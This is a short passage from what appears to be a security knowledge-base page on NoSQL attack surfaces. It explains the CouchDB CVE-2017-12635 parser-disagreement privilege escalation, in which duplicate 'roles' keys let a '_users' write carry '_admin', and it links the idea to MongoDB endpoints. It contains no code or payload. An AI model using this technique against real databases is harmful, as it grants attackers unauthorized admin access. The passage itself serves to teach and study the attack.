6. **Parser disagreement — the neighboring class, owned elsewhere.** The source's other headline NoSQL case is CouchDB's CVE-2017-12635: Erlang-side and JavaScript-side JSON parsers disagreeing about which duplicate `roles` key wins, so a `_users` write passes validation while carrying `_admin`. That mechanism is class-generic parser disagreement, not a MongoDB surface: [[couchdb]] owns the technique, and the vulns vault's http-parameter-pollution and sql-injection pages own the general duplicate-key/parser-mismatch model (separate vault — named here, not linked). One MongoDB-relevant habit to carry away: any endpoint accepting the same parameter in two encodings (item 2) is exactly where two app-side parsers can disagree about what the client sent.
